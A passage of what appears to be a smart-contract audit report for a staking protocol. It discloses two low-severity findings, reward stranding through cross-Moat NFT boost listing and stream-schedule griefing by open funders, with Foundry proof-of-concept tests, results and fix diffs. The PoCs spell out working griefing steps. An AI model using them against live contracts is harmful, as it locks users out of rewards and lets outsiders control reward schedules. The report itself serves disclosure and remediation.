- **Moat A cannot protect its holders.** The listing is made in another Moat, by that Moat's admin.
- **Silent.** Moat A's `MoatLens.pendingPosition()` keeps showing the rewards as pending, though they will never be
  paid.

Principal is not affected: the holder can always unstake the NFT and exit the lock.

## Proof of Concept

Complete PoC file: `test/findings/L12_CrossMoatLockNftBoostStrandsRewards.t.sol`. Every case runs on the production
route: the shared contracts come from `ProtocolDeploy`, and every Moat is deployed with `MoatFactoryV4.deployMoat()`.
Each case runs a control lock beside the escrowed one.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatBase} from "../../src/MoatBase.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatLockNFT} from "../../src/MoatLockNFT.sol";
import {NftBoostModule} from "../../src/NftBoostModule.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [L-12] Moat A's Lockup NFT can be listed as a boost collection in another Moat's NftBoostModule (R-06 only
/// refuses the module's own Moat). While a lock is escrowed there, every reward it earns in Moat A is settled to the
/// module on unstake, which can never claim it. Production route: ProtocolDeploy + MoatFactoryV4.deployMoat.
contract L12_CrossMoatLockNftBoostStrandsRewardsTest is Test {
    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MockERC20 reward;
    MoatV4 a; // the project's existing Moat
    MoatV4 b; // the project's second Moat on the same token (e.g. a V3 migration Moat)
    NftBoostModule modA;
    NftBoostModule modB;
    address lockA;

    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet");
    address stranger = makeAddr("stranger");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address carol = makeAddr("carol");

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, safe);
        token = new MockERC20("Project", "PRJ", 18);
        reward = new MockERC20("Reward", "RWD", 18);

        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        prm.rewardTokens = new address[](1);
        prm.rewardTokens[0] = address(reward);
        vm.startPrank(project);
        MoatFactoryV4.Deployment memory da = p.factory.deployMoat(prm);
        MoatFactoryV4.Deployment memory db = p.factory.deployMoat(prm);
        vm.stopPrank();
        (a, b) = (MoatV4(da.moat), MoatV4(db.moat));
        (modA, modB, lockA) = (NftBoostModule(da.nftBoostModule), NftBoostModule(db.nftBoostModule), da.lockNFT);

        reward.mint(project, 1e30);
        vm.startPrank(project);
        reward.approve(address(a), type(uint256).max);
        reward.approve(address(b), type(uint256).max);
        vm.stopPrank();
        address[3] memory us = [alice, bob, carol];
        for (uint256 i; i < 3; ++i) {
            token.mint(us[i], 1_000_000e18);
            vm.startPrank(us[i]);
            token.approve(address(a), type(uint256).max);
            token.approve(address(b), type(uint256).max);
            vm.stopPrank();
        }
    }

    function _ids(uint256 id) internal pure returns (uint256[] memory r) {
        r = new uint256[](1);
        r[0] = id;
    }

    function _claim(MoatV4 m, address u, uint256[] memory ids) internal returns (uint256 got) {
        address[] memory t = new address[](1);
        t[0] = address(reward);
        uint256 before = reward.balanceOf(u);
        vm.prank(u);
        m.claim(t, ids);
        got = reward.balanceOf(u) - before;
    }

    function _notify(MoatV4 m) internal {
        vm.prank(project);
        m.notifyReward(address(reward), 10_000e18, 10 days);
    }

    function _listInB(uint16 bps) internal {
        vm.startPrank(project);
        modB.setCollection(lockA, bps); // accepted: R-06 only refuses b.lockNFT()
        MoatV4Admin(address(b)).setNftBoostOn(true);
        vm.stopPrank();
    }

    function _escrow(NftBoostModule mod, address u, uint256 id) internal {
        vm.startPrank(u);
        MoatLockNFT(lockA).approve(address(mod), id);
        mod.stake(lockA, id);
        vm.stopPrank();
    }

    function _unescrow(NftBoostModule mod, address u, uint256 id) internal {
        vm.prank(u);
        mod.unstake(lockA, id); // onLockTransfer(id, from = mod) settles the escrow period to the module
    }

    /// 1. A lock escrowed in Moat B's module for a 10-day stream earns nothing; the control lock gets its half.
    function test_1_LockRewardsStrandedInOtherMoatsModule() public {
        vm.prank(project);
        vm.expectRevert(NftBoostModule.NotAllowed.selector);
        modA.setCollection(lockA, 2_500); // R-06: A's own module refuses its Lockup NFT
        _listInB(2_500); // ...but B's module accepts it

        vm.prank(alice);
        uint256 idAlice = a.lock(1_000e18, 365 days);
        vm.prank(bob);
        uint256 idBob = a.lock(1_000e18, 365 days); // control
        _notify(a);

        _escrow(modB, alice, idAlice);
        vm.warp(block.timestamp + 10 days);
        _unescrow(modB, alice, idAlice);

        uint256 aliceGot = _claim(a, alice, _ids(idAlice));
        uint256 bobGot = _claim(a, bob, _ids(idBob));
        uint256 stranded = a.owed(address(reward), address(modB));
        assertEq(aliceGot, 0, "victim: nothing");
        assertApproxEqAbs(bobGot, 5_000e18, 1e6, "control: half the stream");
        assertApproxEqAbs(stranded, 5_000e18, 1e6, "credited to a module that cannot claim");
        assertEq(reward.balanceOf(address(modB)), 0);

        vm.prank(safe);
        vm.expectRevert(MoatBase.ZeroAmount.selector);
        MoatV4Admin(address(a)).sweepSurplus(address(reward)); // reserved as owed: not surplus
    }

    /// 2. The README migration scenario: a +25% boost in Moat B gains far less than the lock loses in Moat A, and
    ///    the lost share is destroyed, not redistributed.
    function test_2_MigrationBoostIsANetLoss() public {
        _listInB(2_500);
        vm.prank(alice);
        uint256 idAlice = a.lock(1_000e18, 365 days);
        vm.prank(bob);
        uint256 idBob = a.lock(1_000e18, 365 days);
        vm.prank(alice);
        b.stake(1_000e18);
        vm.prank(carol);
        b.stake(1_000e18);
        _notify(a);
        _notify(b);

        _escrow(modB, alice, idAlice);
        vm.warp(block.timestamp + 10 days);
        _unescrow(modB, alice, idAlice);

        uint256 lossInA = a.owed(address(reward), address(modB));
        uint256 gainInB = _claim(b, alice, new uint256[](0)) - 5_000e18; // vs an unboosted 50/50 split
        emit log_named_decimal_uint("Moat A: lost by alice (stranded) ", lossInA, 18);
        emit log_named_decimal_uint("Moat B: alice's boost gain       ", gainInB, 18);
        emit log_named_decimal_uint("Alice net loss                   ", lossInA - gainInB, 18);
        assertEq(_claim(a, alice, _ids(idAlice)), 0);
        assertApproxEqAbs(_claim(a, bob, _ids(idBob)), 5_000e18, 1e6, "not redistributed to bob");
        assertApproxEqAbs(gainInB, 555_555555555555555555, 1e6);
        assertApproxEqAbs(lossInA - gainInB, 4_444_444444444444444444, 1e6);
    }

    /// 3. No role in Moat A is needed: a stranger deploys a genuine Moat B on an unrelated token and lists A's locks
    ///    at +100%. A's project cannot delist it, the Safe's delisting does not release an escrowed lock, and A's
    ///    preview shows rewards as pending that will never be paid. The stranger gains nothing.
    function test_3_StrangerMoatNeedsNoRoleInA() public {
        MockERC20 junk = new MockERC20("Junk", "JNK", 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(junk);
        vm.prank(stranger);
        MoatFactoryV4.Deployment memory ds = p.factory.deployMoat(prm);
        NftBoostModule modS = NftBoostModule(ds.nftBoostModule);
        assertTrue(p.factory.isMoat(ds.moat), "a genuine platform Moat");
        vm.startPrank(stranger);
        modS.setMaxBpsPerAccount(10_000);
        modS.setCollection(lockA, 10_000);
        vm.stopPrank();
        vm.prank(project);
        vm.expectRevert(NftBoostModule.NotAuthorized.selector);
        modS.setCollection(lockA, 0); // Moat A's project has no say

        vm.prank(alice);
        uint256 idAlice = a.lock(1_000e18, 365 days);
        vm.prank(bob);
        uint256 idBob = a.lock(1_000e18, 365 days);
        _notify(a);
        _escrow(modS, alice, idAlice);
        vm.prank(safe);
        modS.setCollection(lockA, 0); // the Safe delists: only new stakes stop

        vm.warp(block.timestamp + 5 days);
        assertApproxEqAbs(p.lens.pendingPosition(a, idAlice, address(reward)), 2_500e18, 1e6, "shown as pending");
        vm.warp(block.timestamp + 5 days);
        _unescrow(modS, alice, idAlice);

        assertEq(_claim(a, alice, _ids(idAlice)), 0);
        assertApproxEqAbs(_claim(a, bob, _ids(idBob)), 5_000e18, 1e6);
        assertApproxEqAbs(a.owed(address(reward), address(modS)), 5_000e18, 1e6);
        assertEq(reward.balanceOf(stranger), 0, "no profit for the lister");
    }

    /// 4. The loss is exactly the escrow period: rewards before it are kept; everything after, including the 1x part
    ///    after the lock expires inside the escrow, is lost. Nothing else is lost.
    function test_4_LossIsExactlyTheEscrowPeriod() public {
        _listInB(2_500);
        vm.prank(alice);
        uint256 id = a.lock(1_000e18, 5 days);
        vm.prank(bob);
        a.stake(1_000e18);
        _notify(a);

        vm.warp(block.timestamp + 2 days);
        uint256 preEscrow = p.lens.pendingPosition(a, id, address(reward));
        _escrow(modB, alice, id); // the escrow transfer settles days 0-2 to alice
        vm.warp(block.timestamp + 8 days); // past the lock's end (day 5) and the stream's end
        uint256 pendingAtUnstake = p.lens.pendingPosition(a, id, address(reward));
        _unescrow(modB, alice, id);

        uint256 aliceGot = _claim(a, alice, _ids(id));
        uint256 bobGot = _claim(a, bob, new uint256[](0));
        uint256 stranded = a.owed(address(reward), address(modB));
        assertApproxEqAbs(aliceGot, preEscrow, 1e6, "only the pre-escrow part");
        assertApproxEqAbs(stranded, pendingAtUnstake, 1e6, "days 2-10, bonus and 1x parts");
        assertApproxEqAbs(aliceGot + bobGot + stranded, 10_000e18, 1e6);
    }

    /// 5. No recovery path, even in emergency: a 5x lock that is the Moat's only position loses the whole stream.
    function test_5_NoRecoveryEvenInEmergency() public {
        _listInB(2_500);
        vm.prank(alice);
        uint256 id = a.lock(1_000e18, 730 days);
        _notify(a);
        _escrow(modB, alice, id);
        vm.warp(block.timestamp + 10 days);
        _unescrow(modB, alice, id);
        uint256 stranded = a.owed(address(reward), address(modB));
        assertApproxEqAbs(stranded, 10_000e18, 1e6, "the whole stream");

        vm.startPrank(safe);
        MoatV4Admin(address(a)).enterEmergency();
        address[] memory hs = new address[](1);
        hs[0] = address(modB);
        MoatV4Admin(address(a)).emergencyReturnHolders(hs); // skipped: code and no recipient
        vm.expectRevert(MoatBase.ZeroAmount.selector);
        MoatV4Admin(address(a)).sweepSurplus(address(reward));
        vm.stopPrank();
        assertEq(a.owed(address(reward), address(modB)), stranded);
        assertEq(_claim(a, alice, _ids(id)), 0);
    }
}
```

Run:

```sh
forge test --match-path test/findings/L12_CrossMoatLockNftBoostStrandsRewards.t.sol -vv
```

Result (5/5 pass on both the `shanghai` and `paris` builds):

```
Ran 5 tests for test/findings/L12_CrossMoatLockNftBoostStrandsRewards.t.sol:L12_CrossMoatLockNftBoostStrandsRewardsTest
[PASS] test_1_LockRewardsStrandedInOtherMoatsModule()
[PASS] test_2_MigrationBoostIsANetLoss()
Logs:
  Moat A: lost by alice (stranded) : 4999.999999999999999999
  Moat B: alice's boost gain       : 555.555555555555555555
  Alice net loss                   : 4444.444444444444444444
[PASS] test_3_StrangerMoatNeedsNoRoleInA()
[PASS] test_4_LossIsExactlyTheEscrowPeriod()
[PASS] test_5_NoRecoveryEvenInEmergency()
Suite result: ok. 5 passed; 0 failed; 0 skipped
```

| Test | Setup                                                                                                                                                | Result                                                                                                                                                                                                |
| ---- | ---------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 1    | The project lists Moat A's Lockup NFT in Moat B's module (+25%). Alice escrows her lock for a 10,000 RWD, 10-day stream; Bob keeps an identical lock | A's own module refuses the listing; B's accepts it. Alice 0, Bob 5,000, **5,000 stranded** in `owed[RWD][moduleB]`. `sweepSurplus()` reverts                                                          |
| 2    | The same listing as a migration incentive; Alice also stakes 1,000 in Moat B                                                                         | Gain in B +555.56, loss in A −5,000: **net −4,444.44 RWD**. Bob still gets exactly 5,000: the lost share is destroyed, not redistributed                                                              |
| 3    | A stranger with no role in A deploys a Moat on an unrelated token and lists A's locks at +100%                                                       | A's project cannot delist (`NotAuthorized`); the Safe's delisting does not release the escrowed lock; the lens shows 2,500 pending on day 5. Alice 0, Bob 5,000, 5,000 stranded; the stranger gains 0 |
| 4    | A 5-day lock escrowed on day 2, unstaked on day 10                                                                                                   | Days 0–2 kept; days 2–10 lost, including the 1x part after expiry. Alice + Bob + stranded = 10,000 exactly                                                                                            |
| 5    | A 5x lock that is the Moat's only position; then emergency                                                                                           | **The whole 10,000 stream stranded.** The emergency push skips the module; `sweepSurplus()` reverts                                                                                                   |

## Recommendation

Refuse **any** Moat's Lockup NFT, and check it in `stake()` as well as in `setCollection()`. A genuine Lockup NFT is
bound to a Moat whose `lockNFT()` returns that same NFT, which the module can check without knowing the factory.
Static calls keep ordinary ERC-721 collections working.

```diff
 // src/NftBoostModule.sol
 function setCollection(address collection, uint16 bps) external onlyManager {
     if (bps > HARD_CAP_BPS) revert BadBps();
-    // R-06: Lockup NFTs are attached in the Moat itself, never staked here.
-    if (collection == moat.lockNFT()) revert NotAllowed();
+    // R-06: no Moat's Lockup NFT may be staked here; its rewards would settle to this module.
+    if (bps != 0 && (collection == moat.lockNFT() || _isMoatLockNFT(collection))) revert NotAllowed();
     collectionBps[collection] = bps;
     emit CollectionSet(collection, bps);
 }

 function stake(address collection, uint256 tokenId) external nonReentrant {
     uint16 bps = collectionBps[collection];
     if (bps == 0) revert NotAccepted();
+    if (_isMoatLockNFT(collection)) revert NotAllowed(); // also covers a collection listed before it existed
     if (stakes[collection][tokenId].owner != address(0)) revert NotAllowed();

+/// True if `collection` is a Moat Lockup NFT: bound to a contract whose lockNFT() is `collection`.
+function _isMoatLockNFT(address collection) private view returns (bool) {
+    address m = _readAddress(collection, abi.encodeWithSignature("moat()"));
+    return m != address(0) && m.code.length != 0
+        && _readAddress(m, abi.encodeWithSignature("lockNFT()")) == collection;
+}
+
+function _readAddress(address target, bytes memory data) private view returns (address) {
+    (bool ok, bytes memory ret) = target.staticcall(data);
+    if (!ok || ret.length < 32) return address(0);
+    uint256 word = abi.decode(ret, (uint256));
+    return word >> 160 == 0 ? address(uint160(word)) : address(0);
+}
```

Why the check is needed in `stake()` too: a Lockup NFT's address is predictable before its Moat is deployed
(`ReceiptDeployer` uses `CREATE`). Listed in advance, it has no code yet, the static calls read nothing, and
`setCollection()` accepts it. Only a check at stake time catches it.

Notes:

- `setCollection(collection, 0)` (delisting) stays allowed for any collection.
- Cost: staking an ordinary NFT goes from 171,181 to 172,112 gas (+931), measured through the factory.
- A genuine Lockup NFT cannot evade the check: `MoatLockNFT.moat()` is set once by `bind()`, and the bound Moat's
  immutable `lockNFT` points back to it.
- `_readAddress()` reads the return word as a `uint256` and rejects dirty upper bits, so a non-standard collection that
  returns odd data is treated as "not a Lockup NFT" instead of reverting.

Verified on a patched copy with exactly this diff, deployed through the factory:

- Another Moat's Lockup NFT and the Moat's own are refused at `setCollection()`.
- A Lockup NFT listed before its Moat existed is refused at `stake()`.
- An ordinary ERC-721 is listed, staked and unstaked normally, and delisting works.
- All 5 PoC cases revert `NotAllowed` at the listing.
- No test in the team's suite fails. The only tests that now fail are the ones that list another Moat's Lockup NFT,
  which the fix refuses by design.
- `NftBoostModule` is 4,079 bytes and `ReceiptDeployer`, which holds its creation code, 16,816 bytes (limit 24,576).

The 5 cases above should be added to the team's suite as regression tests.

## Team Response

Fixed.

# [L-13] R-11 Only Stops 1-Wei Griefing: Open Funders With Remainders Above 0.1% of the Admin's Next Funding Can Indefinitely Block Shorter Admin Streams

## Severity

Low Risk

**Impact: Medium.** An actor with no role controls the Moat's reward schedule: the project cannot run a campaign of
the planned size that ends before the griefer's stream, and stretching the campaign moves rewards from short-term
stakers to whoever stays. No principal is at risk and no reward is lost overall.

**Likelihood: Low.** A primary admin must have turned on `openFunding` (off by default). The griefer pays for every
stream it funds, about 0.22% of the admin's campaign per 90 days to keep the block in place.

## Description

With `openFunding` on, anyone can call `notifyReward()`. R-11 found that an open funder could start a 1-wei stream over
the maximum duration and stop admins from running any shorter stream. The fix (revised by R-16) lets a running
stream end sooner only if its remainder is "dust", defined as **0.1% of the new funding**:

```solidity
if (newFinish < finish && remaining > (amount * RATE) / 1_000) revert StreamWouldShorten();
```

The threshold scales with the victim's amount. An open funder who keeps a remainder just above `X / 1000` (X being the
admin's next funding) blocks that funding exactly as the 1-wei stream did before R-11; the fix closed only the 1-wei
case. The lock-out has three properties:

1. **Switching open funding off does not end it.** `setOpenFunding(false)` stops new open funding but leaves the
   griefer's stream running. The admin is locked out until the remainder decays to `X / 1000`: about 8 of 90 days for
   a griefer at 0.11% of X, and about 81 days at 1%.
2. **While open funding stays on, it lasts indefinitely.** The griefer re-extends to a fresh 90-day finish every few
   days, paying just enough to keep the rate (`StreamRateWouldDrop` only stops lower rates).
3. **The admin's only immediate way out costs 1000x what the griefer leaves in the stream.** A campaign of the planned
   size is refused. The admin must either fund at least 1000x the griefer's remainder (+10% of X against a 0.11%
   griefer, 10x X against a 1% griefer) or accept a stream that ends at the griefer's finish or later.
   `distributeReward()` pays current points at once and can be front-run by a stake, so it does not replace a streamed
   campaign.

R-16 is why the threshold cannot simply be loosened: any exemption lets someone compress a funded stream. The root
cause is that a caller with no role can choose a stream's **finish**.

## Location of Affected Code

`notifyReward()`: anyone may fund, and choose the duration, while `openFunding` is on:

File: [src/MoatV4.sol#L343-L348](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L343-L348)

```solidity
function notifyReward(address token, uint256 amount, uint256 duration) external nonReentrant {
    if (!openFunding && !_isRewardsAdmin(msg.sender)) revert NotAuthorized();
    uint256 received = _pull(IERC20(token), amount);
    _credit(_rewards[token], received);
    _startStream(token, received, duration);
}
```

`_startStream()`: the dust rule is relative to the NEW funding:

File: [src/MoatV4.sol#L399-L409](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L399-L409)

```solidity
uint256 remaining = finish > ts ? (finish - ts) * rate : 0;
uint256 newFinish = ((ts + duration + DAY - 1) / DAY) * DAY;
uint256 newRate = (amount * RATE + remaining) / (newFinish - ts);
if (finish > ts) {
    // A running stream may end sooner only if what is left of it is dust (at most 0.1% of the
    // new funding). Compressing a funded stream would let whoever holds points in the shorter
    // window take it (R-16), and that holds for admins too. The dust exception stops a 1-wei
    // stream over the maximum duration from locking everyone else out until it ends (R-11).
    if (newFinish < finish && remaining > (amount * RATE) / 1_000) revert StreamWouldShorten();
    if (newRate < rate) revert StreamRateWouldDrop();
}
```

`setOpenFunding()`: switching open funding off leaves the running stream in place:

File: [src/MoatV4Admin.sol#L143-L146](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L143-L146)

```solidity
function setOpenFunding(bool open) external viaMoat onlyPrimaryAdmin {
    openFunding = open;
    emit OpenFundingSet(open);
}
```

## Impact

| Party                                           | Effect                                                                                                                                                                                                |
| ----------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Project (rewards admin)                         | Cannot run a campaign of the planned size shorter than the griefer's stream: a 7-day campaign is refused for ~8 days (0.11% griefer), ~81 days (1% griefer), or indefinitely while open funding is on |
| Short-term staker who leaves at the planned end | If the admin stretches a 1,000,000 RWD 7-day campaign to 90 days: **44,493 RWD instead of 499,999**                                                                                                   |
| Griefer who also stakes and stays               | **956,607 RWD instead of 499,999** in the same run, after spending 1,100 RWD                                                                                                                          |

- **Schedule control by a non-trusted actor.** Whoever funds a long stream first decides the earliest finish of every
  later admin campaign.
- **Reward transfer between stakers.** When the admin stretches a campaign to fund it at all, short-term stakers lose
  over 90% of what they would have earned, and long-term stakers, the griefer included, gain it.
- **Cheap to sustain.** Keeping the admin locked out for 90 days costs the griefer 2,200 RWD (0.22% of the campaign),
  and that money goes to stakers, including the griefer.

## Proof of Concept

Complete PoC file: `test/findings/L13_OpenFunderBlocksShorterAdminStreams.t.sol`. Every case runs on the production
route: the shared contracts come from `ProtocolDeploy`, and the Moat is deployed with `MoatFactoryV4.deployMoat()`. The
project wallet is the primary admin and funds rewards; `carol` is any address. Each case first runs the admin's
campaign without a griefer as the control.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatBase} from "../../src/MoatBase.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [L-13] R-11's dust rule is relative to the NEW funding (0.1%). With open funding on, any caller who leaves a
/// stream remainder above 0.1% of the admin's next funding blocks every shorter admin stream: until the remainder
/// decays (open funding switched off) or indefinitely (open funding on). Production route: ProtocolDeploy + factory.
contract L13_OpenFunderBlocksShorterAdminStreamsTest is Test {
    uint256 constant T0 = 1_000 days; // a day boundary
    uint256 constant X = 1_000_000e18; // the admin's planned 7-day campaign

    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MockERC20 reward;
    MoatV4 m;

    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet"); // primary admin, funds rewards
    address bob = makeAddr("bob"); // short-term staker: leaves at the planned campaign end
    address carol = makeAddr("carol"); // open funder (griefer), also a long-term staker

    function setUp() public {
        vm.warp(T0);
        p = ProtocolDeploy.deploy(safe, safe);
        token = new MockERC20("Project", "PRJ", 18);
        reward = new MockERC20("Reward", "RWD", 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        prm.rewardTokens = new address[](1);
        prm.rewardTokens[0] = address(reward);
        vm.prank(project);
        m = MoatV4(p.factory.deployMoat(prm).moat);
        address[3] memory us = [project, bob, carol];
        for (uint256 i; i < 3; ++i) {
            token.mint(us[i], 1_000_000e18);
            reward.mint(us[i], 100_000_000e18);
            vm.startPrank(us[i]);
            token.approve(address(m), type(uint256).max);
            reward.approve(address(m), type(uint256).max);
            vm.stopPrank();
        }
        vm.prank(bob);
        m.stake(1_000e18);
        vm.prank(carol);
        m.stake(1_000e18);
        vm.prank(project);
        MoatV4Admin(address(m)).setOpenFunding(true);
    }

    function _grief(uint256 y) internal {
        vm.prank(carol); // any address while open funding is on
        m.notifyReward(address(reward), y, 90 days);
    }

    function _admin(uint256 amount, uint256 duration) internal returns (bool ok) {
        vm.prank(project);
        try m.notifyReward(address(reward), amount, duration) {
            ok = true;
        } catch (bytes memory e) {
            assertEq(bytes4(e), MoatBase.StreamWouldShorten.selector, "refused only by the no-shorten rule");
        }
    }

    function _openFundingOff() internal {
        vm.prank(project);
        MoatV4Admin(address(m)).setOpenFunding(false);
    }

    function _claim(address u) internal returns (uint256 got) {
        address[] memory t = new address[](1);
        t[0] = address(reward);
        uint256 b = reward.balanceOf(u);
        vm.prank(u);
        m.claim(t, new uint256[](0));
        got = reward.balanceOf(u) - b;
    }

    /// 1. A 90-day stream of 0.11% of X blocks the admin's 7-day campaign until ~day 8, and one of 1% until ~day 81,
    ///    even though open funding is switched off at once. Control: without the griefer the campaign is accepted.
    function test_1_OneStreamLocksOutTheAdminAfterOpenFundingIsOff() public {
        uint256 s = vm.snapshotState();
        assertTrue(_admin(X, 7 days), "control: accepted");
        vm.revertToState(s);

        _grief(1_100e18); // 0.11% of X
        _openFundingOff(); // does not end the running stream
        assertFalse(_admin(X, 7 days), "day 0: refused");
        vm.warp(T0 + 7 days);
        assertFalse(_admin(X, 7 days), "day 7: refused");
        vm.warp(T0 + 9 days);
        assertTrue(_admin(X, 7 days), "day 9: accepted");
        vm.revertToState(s);

        _grief(10_000e18); // 1% of X
        _openFundingOff();
        vm.warp(T0 + 80 days);
        assertFalse(_admin(X, 7 days), "day 80: refused");
        vm.warp(T0 + 82 days);
        assertTrue(_admin(X, 7 days), "day 82: accepted");
    }

    /// 2. While open funding stays on, re-extending to a fresh 90-day finish every 5 days blocks the admin
    ///    indefinitely, for less than 0.25% of X per 90 days.
    function test_2_IndefiniteWhileOpenFundingIsOn() public {
        _grief(1_100e18);
        uint256 spent = 1_100e18;
        for (uint256 k; k < 18; ++k) {
            vm.warp(block.timestamp + 5 days);
            (,, uint64 fin, uint256 rate,,,,) = MoatV4Admin(address(m)).rewards(address(reward));
            uint256 amt = (rate * (block.timestamp + 90 days - fin)) / 1e9 + 1; // the least that keeps the rate
            vm.prank(carol);
            m.notifyReward(address(reward), amt, 90 days);
            spent += amt;
            assertFalse(_admin(X, 7 days), "refused every time");
        }
        emit log_named_decimal_uint("griefer's total spend over 90 days", spent, 18);
        assertLt(spent, (X * 25) / 10_000, "< 0.25% of X");
    }

    /// 3. The effect on stakers: the admin can only fund by stretching the campaign to the griefer's 90-day finish.
    ///    A short-term staker who leaves at the planned end gets a fraction of the control amount; the griefer, who
    ///    also stakes and stays, gets most of the campaign.
    function test_3_StretchedCampaignMovesRewardsToWhoeverStays() public {
        uint256 s = vm.snapshotState();
        assertTrue(_admin(X, 7 days), "control");
        vm.warp(block.timestamp + 8 days);
        uint256 bobControl = _claim(bob);
        vm.revertToState(s);

        _grief(1_100e18);
        assertFalse(_admin(X, 7 days), "7-day campaign refused");
        assertTrue(_admin(X, 90 days), "only a campaign to the griefer's finish is accepted");
        vm.warp(block.timestamp + 8 days); // the planned end has passed
        uint256 bobCase = _claim(bob);
        vm.prank(bob);
        m.unstake(1_000e18); // bob leaves as planned
        vm.warp(block.timestamp + 90 days);
        uint256 carolCase = _claim(carol);

        emit log_named_decimal_uint("short-term staker, control (7-day campaign)", bobControl, 18);
        emit log_named_decimal_uint("short-term staker, stretched to 90 days    ", bobCase, 18);
        emit log_named_decimal_uint("griefer who stakes and stays               ", carolCase, 18);
        assertApproxEqRel(bobControl, X / 2, 1e15);
        assertLt(bobCase, bobControl / 10, "short-term staker loses over 90%");
        assertGt(carolCase, (X * 9) / 10, "the griefer collects most of the campaign");
    }

    /// 4. The admin's only immediate way out is to fund at least 1000x the griefer's remainder.
    function test_4_OverrideCostsTheAdmin1000xTheRemainder() public {
        uint256 s = vm.snapshotState();
        _grief(1_100e18); // 0.11% of X
        assertFalse(_admin(X, 7 days));
        assertTrue(_admin(1_101_000e18, 7 days), "+10% of X: accepted");
        vm.revertToState(s);

        _grief(10_000e18); // 1% of X
        assertFalse(_admin(9_999_000e18, 7 days), "just under 1000x: refused");
        assertTrue(_admin(10_000_000e18, 7 days), "10x X: accepted");
    }
}
```

Run:

```sh
forge test --match-path test/findings/L13_OpenFunderBlocksShorterAdminStreams.t.sol -vv
```

Result (4/4 pass on both the `shanghai` and `paris` builds):

```
Ran 4 tests for test/findings/L13_OpenFunderBlocksShorterAdminStreams.t.sol:L13_OpenFunderBlocksShorterAdminStreamsTest
[PASS] test_1_OneStreamLocksOutTheAdminAfterOpenFundingIsOff()
[PASS] test_2_IndefiniteWhileOpenFundingIsOn()
Logs:
  griefer's total spend over 90 days: 2200.000000000000000016
[PASS] test_3_StretchedCampaignMovesRewardsToWhoeverStays()
Logs:
  short-term staker, control (7-day campaign): 499999.999999999999999999
  short-term staker, stretched to 90 days    : 44493.333333333333333333
  griefer who stakes and stays               : 956606.666666666666666666
[PASS] test_4_OverrideCostsTheAdmin1000xTheRemainder()
Suite result: ok. 4 passed; 0 failed; 0 skipped
```

| Test | Setup                                                                                                             | Result                                                                                                                                |
| ---- | ----------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------- |
| 1    | A 90-day open-funded stream of 0.11% of X (X = 1,000,000 RWD), then of 1%; open funding switched off at once      | Control: the 7-day campaign is accepted. 0.11%: refused on days 0 and 7, accepted on day 9. 1%: refused on day 80, accepted on day 82 |
| 2    | A 0.11% stream, re-extended to a fresh 90-day finish every 5 days with the least amount that keeps the rate       | The campaign is refused 18 times out of 18 over 90 days; the griefer spends 2,200 RWD (< 0.25% of X)                                  |
| 3    | The admin stretches the campaign to the griefer's 90-day finish; Bob leaves at the planned end, the griefer stays | Bob receives 44,493 RWD (control: 499,999); the griefer receives 956,607                                                              |
| 4    | The admin tries to override with a larger campaign                                                                | 0.11% griefer: 1,101,000 (+10%) is accepted. 1% griefer: 9,999,000 refused, 10,000,000 (10x X) accepted                               |

## Recommendation

Keep R-16's rule (nobody shortens a funded stream) and remove the lever: a caller who is not a rewards admin must not
choose a stream's finish. Open funders may add to a running stream, or start a stream of at most the minimum duration,
but never set a later finish.

```diff
 // src/MoatV4.sol
 function notifyReward(address token, uint256 amount, uint256 duration) external nonReentrant {
     if (!openFunding && !_isRewardsAdmin(msg.sender)) revert NotAuthorized();
     uint256 received = _pull(IERC20(token), amount);
     _credit(_rewards[token], received);
-    _startStream(token, received, duration);
+    _startStream(token, received, duration, !_isRewardsAdmin(msg.sender));
 }

 // renotifyUndistributed
-    _startStream(token, amt, duration);
+    _startStream(token, amt, duration, false);

-function _startStream(address token, uint256 amount, uint256 duration) internal {
+function _startStream(address token, uint256 amount, uint256 duration, bool openFunder) internal {
     ...
     uint256 newFinish = ((ts + duration + DAY - 1) / DAY) * DAY;
+    if (openFunder) {
+        // Open funders cannot set the schedule: no finish later than the running stream's,
+        // or than the shortest allowed stream when none is running.
+        uint256 earliest = ((ts + minStreamDuration + DAY - 1) / DAY) * DAY;
+        if (newFinish > (finish > earliest ? finish : earliest)) revert NotAuthorized();
+    }
     uint256 newRate = (amount * RATE + remaining) / (newFinish - ts);
```

Why this is enough: an open funder can then never hold a finish later than the admin's own or later than the shortest
allowed stream, so no admin stream ever has to end after a griefer's. `StreamWouldShorten` and `StreamRateWouldDrop`
are unchanged for everyone.

Notes:

- Behaviour change: with open funding on, an outside funder (a partner, for example) can still add to a running
  stream or run a minimum-length stream, but can no longer start a long stream on its own.
- The team's `test_R11_DustStreamCannotLockAdminsOut()` needs updating: its first step, an open funder's 1-wei 90-day
